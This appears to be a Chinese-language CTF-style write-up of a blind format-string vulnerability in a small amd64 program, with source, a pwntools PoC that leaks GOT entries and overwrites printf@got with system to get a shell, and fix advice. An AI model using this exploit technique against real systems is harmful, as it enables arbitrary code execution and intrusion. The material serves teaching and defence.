# blind_fmt_got 盲注格式化字符串漏洞分析报告

## 1. 执行摘要

| 项目 | 详情 |
|------|------|
| 目标程序 | blind |
| 架构 | amd64 (64位) |
| 漏洞类型 | 盲注格式化字符串漏洞 - GOT劫持 |
| 安全保护 | Partial RELRO, No Canary, NX, No PIE |
| 危害等级 | 高危 |
| 利用难度 | 困难 |

## 2. 漏洞概述

### 2.1 漏洞描述

程序在无限循环中读取用户输入并直接传递给`printf`函数。没有提供二进制文件，需要通过盲注技术泄露程序内存、确定GOT地址、修改GOT表实现代码执行。

### 2.2 源代码分析

```c
#include <stdio.h>
int main() {
  char input[128];
  while (1) {
    read(0, input, 128);
    printf(input);  // 漏洞点
    fflush(stdout);
  }
  return 0;
}
```

### 2.3 漏洞成因

程序未对用户输入进行过滤，直接将其作为`printf`的格式字符串参数，且可以无限次触发漏洞。

## 3. 安全保护分析

| 保护机制 | 状态 | 影响 |
|---------|------|------|
| RELRO | Partial | GOT表可写，可劫持函数 |
| Stack Canary | 未启用 | 可直接覆盖返回地址 |
| NX | 启用 | 无法执行栈上代码 |
| PIE | 未启用 | 程序地址固定 |

## 4. 盲注利用技术

### 4.1 内存泄露技术

```python
def leak_addr(addr):
    payload = '%00008$s' + 'STARTEND' + p64(addr)
    sh.sendline(payload)
    data = sh.recvuntil('STARTEND', drop=True)
    return data
```

- `%00008$s`: 以固定宽度输出字符串
- `STARTEND`: 标记用于识别泄露数据的边界
- `p64(addr)`: 要泄露的地址

### 4.2 二进制重建

通过逐字节泄露程序代码段(0x400000-0x401000)，重建部分二进制文件用于分析。

### 4.3 利用策略

1. **泄露程序内存**: 重建部分二进制，确定GOT表地址
2. **泄露libc地址**: 泄露read@got获取libc基址
3. **计算system地址**: 使用LibcSearcher确定libc版本
4. **修改GOT表**: 将printf@got修改为system
5. **触发利用**: 发送`/bin/sh`触发shell

### 4.4 关键地址

| 地址 | 内容 | 用途 |
|------|------|------|
| 0x601020 | read@got | 泄露libc地址 |
| 0x601018 | printf@got | 修改为system |

## 5. 漏洞验证

### 5.1 PoC

```python
# 泄露read地址
payload = '%00008$s' + 'STARTEND' + p64(READ_GOT)
sh.sendline(payload)
read_addr = u64(sh.recvuntil('STARTEND', drop=True).ljust(8, '\x00'))

# 修改printf@got
payload = fmtstr_payload(6, {PRINTF_GOT: system_addr}, 0, write_size='short')
sh.sendline(payload)

# 触发shell
sh.sendline('/bin/sh;')
```

### 5.2 预期结果

成功获取shell，可以执行任意命令。

## 6. 盲注技术要点

### 6.1 NULL字节处理

泄露遇到NULL字节会停止，需要逐字节泄露或使用多个payload。

### 6.2 换行符处理

payload包含换行符(0x0a)会被截断，需要避免使用。

### 6.3 短写入技术

使用`write_size='short'`避免payload过长被截断。

## 7. 影响范围

- 可以泄露任意内存地址内容
- 可以修改GOT表实现函数劫持
- 可以执行任意代码，获取系统控制权

## 8. 修复建议

### 8.1 代码修复

```c
// 修复前
printf(input);

// 修复后
printf("%s", input);
```

### 8.2 编译选项

```bash
# 启用Full RELRO
gcc -Wl,-z,relro,-z,now -o blind blind.c
```

### 8.3 其他措施

- 限制输入长度
- 限制循环次数
- 禁用%n格式符

## 9. 参考资料

- [Blind Format String Attack](https://www.ctfrecipes.com/pwn/stack-exploitation/arbitrary-memory-read/)
- [CWE-134: Use of Externally-Controlled Format String](https://cwe.mitre.org/data/definitions/134.html)
